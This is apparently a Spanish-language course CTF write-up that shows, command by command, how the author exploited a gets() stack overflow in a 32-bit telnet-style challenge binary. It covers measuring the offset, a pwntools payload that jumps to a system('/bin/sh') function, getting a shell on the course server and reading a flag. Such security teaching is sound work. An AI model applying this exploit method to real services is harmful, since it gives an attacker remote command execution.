# Análisis de la Parte 2 — proceso completo, paso a paso

Este documento explica, en orden cronológico y con los comandos exactos,
cómo se llegó desde tener solo el binario `telnet.4/telnetd4.32.bin` hasta
un exploit funcional que obtiene una shell remota y lee la flag. Sirve de
base para la metodología de análisis que pide la memoria técnica (Parte 4).

## 1. Identificación del binario

Antes de tocar nada, se comprobó qué tipo de binario era, porque eso
condiciona qué herramientas usar (gdb de 32 bits, direcciones de 4 bytes,
convención de llamada cdecl, etc.):

```sh
file telnet.4/telnetd4.32.bin
```

Resultado:

```
telnet.4/telnetd4.32.bin: ELF 32-bit LSB executable, Intel 80386, version 1
(GNU/Linux), statically linked, BuildID[sha1]=10e101da39c67815e5e1e2ac8cb4f0b15fafc078,
for GNU/Linux 3.2.0, not stripped
```

Puntos importantes de esta salida:

- **32 bits, Intel 80386** → arquitectura contraria a `biblioteca_64`
  (64 bits), que es lo que pide el enunciado.
- **Estáticamente enlazado** → todas las funciones de glibc están
  incluidas en el propio binario, lo que explica por qué `nm` lista
  cientos de símbolos de glibc además de las propias del reto.
- **No stripped** → los nombres de función originales siguen presentes,
  lo cual simplificó mucho el análisis (no hubo que adivinar funciones
  por patrones de bytes).

## 2. Protecciones del binario

```sh
checksec --file=telnet.4/telnetd4.32.bin
```

Resultado:

```
[*] '.../telnetd4.32.bin'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

Lectura de cada campo, pensando ya en el exploit:

- **NX enabled**: no se puede saltar a shellcode inyectado en la pila.
  Hay que reutilizar código ya presente en el binario (en este caso,
  saltar directamente a una función existente, `execute_cmd`, en vez de
  construir una cadena ROP).
- **No PIE, base `0x8048000`**: las direcciones del binario son fijas en
  cada ejecución. Esto es clave: significa que la dirección de
  `execute_cmd` se puede calcular una vez (con `nm`/`objdump`) y
  reutilizar siempre, sin tener que filtrar ninguna dirección en tiempo
  de ejecución.
- **Stack: Canary found**: a priori preocupante, porque un canario de
  pila detecta la sobrescritura del buffer antes de llegar a la
  dirección de retorno y aborta el proceso. Había que comprobar si la
  función que íbamos a explotar estaba realmente protegida por él (ver
  sección 4): el checksec informa del binario en conjunto, no función
  por función.

## 3. Localización de la función vulnerable

Como el binario no está *stripped*, se listaron primero los símbolos
propios del reto (no de glibc) para tener un mapa de por dónde buscar:

```sh
nm telnet.4/telnetd4.32.bin | grep -i -E "execute_cmd|win|login|user"
```

Esto mostró, entre otros:

```
0804a052 T execute_cmd
08049af3 T readUserPass
08049995 T verifyUserPass
```

`execute_cmd` es, por el nombre y por el enunciado de la Parte 2
("debe llegar a `execute_cmd`"), el objetivo final del salto. Faltaba
encontrar **de dónde** se puede controlar el flujo de ejecución para
llegar ahí.

Se desensamblaron las dos funciones candidatas de entrada de datos de
usuario:

```sh
objdump -d --disassemble=readUserPass telnet.4/telnetd4.32.bin
objdump -d --disassemble=verifyUserPass telnet.4/telnetd4.32.bin
```

En `readUserPass` el único punto de lectura es:

```
8049c7d: push $0xff
8049c82: lea  -0x114(%ebp),%eax
8049c88: push %eax
8049c89: call fgets
```

`fgets` con tamaño `0xff` (255) sobre un buffer de `0x114` (276 bytes):
está acotado, no hay overflow aquí. Esta función solo recorre un fichero
de credenciales (`./etc/passwd`) línea a línea.

En `verifyUserPass`, en cambio:

```
8049a14: lea -0x170(%ebp),%eax
8049a1d: push %eax
8049a1e: call gets
```

`gets()` **no recibe ningún límite de tamaño** como argumento (a
diferencia de `fgets`), y escribe sobre un buffer de pila en
`ebp-0x170`. Esta es la función vulnerable: cualquier entrada más larga
de `0x170` bytes desborda hacia zonas superiores de la pila, incluyendo
el EBP guardado y, justo después, la dirección de retorno.

Para confirmar que efectivamente era explotable (y no solo "sospechoso
a simple vista"), se intentó un primer envío manual de una cadena larga
y se observó el crash real con gdb (ver sección 5), antes de dar nada
por bueno — siguiendo la misma disciplina que en la Parte 1.

## 4. Comprobación del canario en la función concreta

`checksec` había avisado de "Stack: Canary found" para el binario, pero
eso no implica que *todas* las funciones usen canario: el compilador solo
inserta la comprobación (`%gs:0x14` en x86) en las funciones que considera
necesario proteger. Para no asumir nada, se volcó el desensamblado
completo de `verifyUserPass` y se buscó cualquier referencia al
segmento `%gs`:

```sh
objdump -d --disassemble=verifyUserPass telnet.4/telnetd4.32.bin | grep -n -i "gs:"
```

Resultado: **ninguna línea**. `verifyUserPass` no lee ni comprueba el
canario en ningún punto de su código (no hay `mov %gs:0x14,%eax` al
principio ni `xor %gs:0x14,%eax` / `je ...` antes del `leave; ret`).

Para contrastarlo, se buscó en qué funciones del binario sí aparece ese
patrón:

```sh
objdump -d telnet.4/telnetd4.32.bin | grep -B2 "gs:0x14" \
  | grep -E "^0[0-9a-f]+ <" | sort -u
```

Resultado (resumido):

```
080ba960 <dlerror_run>:
080c0250 <.L46>:
...
080d3ca0 <___pthread_cond_timedwait>:
```

Todas internas de glibc, ninguna del código propio del reto. Conclusión:
el canario del binario existe (por eso lo detecta `checksec`) pero
**no cubre `verifyUserPass`**, así que el exploit puede sobrescribir
directamente hasta la dirección de retorno sin tener que leer, filtrar
ni reconstruir ningún valor de canario.

## 5. Preparación del entorno de pruebas en local

Antes de probar nada contra el servidor del profesorado, se preparó una
copia local ejecutable:

```sh
chmod +x telnet.4/telnetd4.32.bin
```

(el fichero del repositorio no tenía el bit de ejecución).

Al ejecutarlo con una entrada de prueba simple:

```sh
timeout 5 ./telnetd4.32.bin <<< $'testuser\n'
```

el proceso crasheaba inmediatamente con SIGSEGV, *antes* incluso de
llegar al prompt de contraseña. Se depuró con gdb para ver dónde:

```sh
gdb -q -batch -ex "run" -ex "bt" --args ./telnetd4.32.bin <<< $'testuser\n'
```

```
Program received signal SIGSEGV, Segmentation fault.
0x0805b14d in fgets ()
#0  0x0805b14d in fgets ()
#1  0x08049c8e in readUserPass ()
#2  0x08049e63 in main ()
```

El crash estaba en `fgets`, llamado desde `readUserPass`, con un
`FILE*` nulo (se comprobó poniendo un breakpoint justo después del
`fopen` y mirando el registro `%eax`, que es donde `fopen` devuelve su
resultado):

```sh
gdb -q -batch -ex "break *0x8049b1e" -ex "run" -ex "p \$eax" \
  --args ./telnetd4.32.bin <<< $'testuser\n'
```

`$eax = 0` → `fopen` devolvió `NULL`. Se inspeccionaron los argumentos
de esa llamada a `fopen` leyendo las cadenas en memoria en el momento
de la llamada:

```sh
gdb -q -batch -ex "break *0x8049b19" -ex "run" \
  -ex "x/s (\$ebx - 0x38fa9)" -ex "x/s (\$ebx - 0x38fa7)" \
  --args ./telnetd4.32.bin <<< $'testuser\n'
```

```
0x80d504b: "r"
0x80d504d: "./etc/passwd"
```

El binario espera encontrar `./etc/passwd` (sin `.txt`) en el directorio
desde el que se ejecuta, y en el repositorio solo existe
`telnet.4/etc/passwd.txt`. Se creó un enlace simbólico para poder
probarlo en local sin modificar el fichero de ejemplo:

```sh
cd telnet.4/etc
ln -sf passwd.txt passwd
```

Repitiendo la ejecución de prueba, el binario ya funcionaba con
normalidad (pedía usuario y contraseña igual que el servicio remoto).

## 6. Medición del offset real con un patrón cíclico

En vez de calcular el offset a mano contando bytes del desensamblado
(aunque el cálculo teórico, `0x170 + 4 = 372`, coincidía después con el
resultado real), se midió de forma empírica con la utilidad `cyclic` de
pwntools, igual que se exige para cualquier offset de BOF en este
proyecto.

Generación del patrón y payload de prueba (usuario cualquiera +
contraseña = patrón de 600 bytes, más largo que cualquier offset
razonable para este buffer):

```python
from pwn import *
pattern = cyclic(600)
with open('payload1.bin', 'wb') as f:
    f.write(b'testuser\n' + pattern + b'\n')
```

Ejecución bajo gdb, capturando el registro EIP en el momento del crash:

```sh
gdb -q -batch -ex "run" -ex "info registers eip" -ex "x/4xb \$esp" \
  --args ./telnetd4.32.bin < payload1.bin
```

Resultado:

```
Program received signal SIGSEGV, Segmentation fault.
0x64616173 in ?? ()
eip            0x64616173          0x64616173
```

El valor que quedó en EIP, `0x64616173`, es un fragmento del propio
patrón cíclico (no una dirección válida), lo cual es justo lo que se
busca: ese valor identifica de forma única la posición exacta dentro
del patrón que cayó sobre la dirección de retorno.

Con `cyclic_find` se traduce ese valor a un offset en bytes:

```python
from pwn import *
context.arch = 'i386'
print(cyclic_find(0x64616173))
```

```
372
```

**Offset confirmado: 372 bytes** desde el primer byte de la contraseña
enviada hasta el primer byte de la dirección de retorno guardada en
pila. Coincide con el cálculo teórico (`0x170` del buffer + `0x4` del
EBP guardado = `0x174` = 372 decimal), pero el valor que se usó en el
exploit es el medido, no el calculado a ojo, siguiendo la regla del
proyecto de no asumir offsets.

## 7. Localización y comprensión de `execute_cmd`

```sh
objdump -d --disassemble=execute_cmd telnet.4/telnetd4.32.bin
```

```
0804a052 <execute_cmd>:
 804a052: push   %ebp
 804a053: mov    %esp,%ebp
 804a055: push   %ebx
 804a056: sub    $0x4,%esp
 804a059: call   get_pc_thunk.ax
 804a05e: add    $0xc3f96,%eax
 804a063: sub    $0xc,%esp
 804a066: lea    -0x38ea8(%eax),%edx
 804a06c: push   %edx
 804a06f: call   __libc_system
```

Es una función muy pequeña que simplemente llama a `system()` con una
cadena fija. Para saber exactamente qué comando ejecuta, se calculó la
dirección efectiva de esa cadena de forma estática (sin necesidad de
ejecutar el binario, porque no tiene PIE y las direcciones son fijas):

- Tras el `call get_pc_thunk.ax`, `%eax` contiene la dirección de la
  instrucción siguiente al `call` (`0x804a05e`).
- Se le suma `0xc3f96` → `0x804a05e + 0xc3f96 = 0x810dff4`.
- La cadena está en `%eax - 0x38ea8` → `0x810dff4 - 0x38ea8 = 0x80d514c`.

Lectura de esa dirección directamente del binario, sin ejecutarlo:

```sh
gdb -q -batch -ex "x/s 0x80D514C" telnet.4/telnetd4.32.bin
```

```
0x80d514c: "/bin/sh "
```

Conclusión: `execute_cmd` ejecuta `system("/bin/sh ")`, es decir, abre
una shell. Como `system()` hereda los descriptores de entrada/salida
del proceso que la llama, al llegar aquí desde una conexión de red esa
shell queda conectada directamente al socket del atacante.

## 8. Verificación local del salto antes de ir contra el servidor real

Con el offset (372) y la dirección de `execute_cmd` (`0x0804a052`) ya
determinados, se construyó el payload de prueba:

```python
from pwn import *
context.arch = 'i386'
offset = 372
execute_cmd_addr = 0x0804a052
payload = b'A' * offset + p32(execute_cmd_addr)
with open('payload2.bin', 'wb') as f:
    f.write(b'testuser\n' + payload + b'\n')
```

Y se verificó, antes de nada remoto, que el flujo de ejecución realmente
salta a `execute_cmd` poniendo un breakpoint justo ahí:

```sh
gdb -q -batch -ex "break execute_cmd" -ex "run" -ex "continue" \
  --args ./telnetd4.32.bin < payload2.bin
```

```
Breakpoint 1, 0x0804a056 in execute_cmd ()
[Detaching after vfork from child process ...]
```

El breakpoint se dispara y gdb informa de un `vfork` (el mecanismo
interno con el que `system()` lanza el proceso hijo que ejecuta
`/bin/sh`). Esto confirma de forma empírica, no solo teórica, que el
control de flujo llega exactamente a `execute_cmd` y que éste ejecuta
una shell, antes de intentarlo contra ningún servidor.

## 9. Prueba contra el servidor remoto real

Solo después de validar todo lo anterior en local se probó contra
`10.6.31.40:4218` (el binario del profesorado, ya accesible por red):

```sh
cd "Trabajo Final SSI Parte 2"
python3 exploit.py 10.6.31.40 4218 --cmd whoami --cmd id
```

Salida:

```
ssi18
uid=1018(ssi18) gid=1018(ssi18) groups=1018(ssi18),100(users)
```

Confirmado: se obtiene ejecución de comandos remota como el usuario
`ssi18`, que es el que ejecuta el binario del profesorado.

## 10. Localización de la flag

El enunciado/notas del proyecto apuntaban a `/flag/flag.txt`, pero esa
ruta no existía en el sistema remoto:

```sh
ls -la /flag/
# ls: cannot access '/flag/': No such file or directory
```

En vez de asumir que la flag no estaba accesible, se buscó por nombre
en todo el sistema de ficheros a través de la propia shell obtenida:

```sh
find / -iname "flag*" 2>/dev/null
```

Entre mucho ruido de `/sys` (ficheros `flags` de dispositivos, que no
tienen nada que ver), apareció:

```
/flags
```

Listando ese directorio:

```sh
ls -la /flags/
```

Se vio una flag por cada usuario del grupo (`ssi01_flag.txt` ...
`ssi36_flag.txt`), cada una con permisos `640` y propiedad de su
usuario correspondiente — es decir, cada copia del binario del
profesorado corre como un usuario distinto y solo puede leer su propia
flag. Se leyó la correspondiente al usuario obtenido (`ssi18`):

```sh
cat /flags/ssi18_flag.txt
```

```
trabajo{db572e8a51665e4a3b4e7b0f06517320}
```

## Resumen de los valores finales usados en el exploit

| Concepto | Valor | Cómo se obtuvo |
|---|---|---|
| Función vulnerable | `verifyUserPass` (`0x08049995`) | Inspección de símbolos (`nm`) + desensamblado (`objdump`), localizando la llamada a `gets()` sin límite |
| Buffer vulnerable | `ebp-0x170` dentro de `verifyUserPass` | Operando de la instrucción `lea` justo antes del `push`/`call gets` |
| Canario en esa función | Ausente | Búsqueda de `%gs:` en el desensamblado de `verifyUserPass`: sin resultados |
| Offset hasta EIP guardado | 372 bytes | `cyclic(600)` como contraseña, crash con `EIP = 0x64616173`, `cyclic_find(0x64616173) = 372` |
| Dirección de salto | `execute_cmd` = `0x0804a052` | `nm`/`objdump`, sin PIE por lo que es constante |
| Efecto del salto | `system("/bin/sh ")` | Cálculo estático de la dirección de la cadena usada por `execute_cmd` y lectura con gdb (`x/s`) |
| Verificación previa | Breakpoint en `execute_cmd` en local, confirmando el `vfork` | gdb contra el binario local antes de probar contra la red |
| Ruta de la flag remota | `/flags/<usuario>_flag.txt` | `find / -iname "flag*"` desde la shell obtenida, tras comprobar que `/flag/flag.txt` no existía |
